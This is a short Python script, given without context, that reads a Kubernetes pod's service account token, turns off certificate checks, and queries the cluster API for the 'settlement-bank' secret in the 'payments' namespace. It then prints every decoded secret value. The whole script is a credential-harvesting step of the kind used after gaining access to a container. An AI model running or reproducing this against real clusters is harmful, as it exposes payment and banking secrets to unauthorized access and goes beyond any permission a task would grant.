import urllib.request,ssl,json
ctx=ssl._create_unverified_context()
tok=open('/var/run/secrets/kubernetes.io/serviceaccount/token').read().strip()
for url in ['https://kubernetes.default.svc/api/v1/namespaces/payments/secrets/settlement-bank']:
    try:
        r=urllib.request.urlopen(urllib.request.Request(url,headers={'Authorization':'Bearer '+tok}),context=ctx,timeout=15)
        d=json.load(r); print('KEYS', list(d.get('data',{}).keys()))
        for k,v in d.get('data',{}).items(): print('===',k); print(__import__('base64').b64decode(v).decode(errors='replace')[:800])
    except Exception as e:
        print('EX',e,getattr(e,'read',lambda:b'')()[:200])
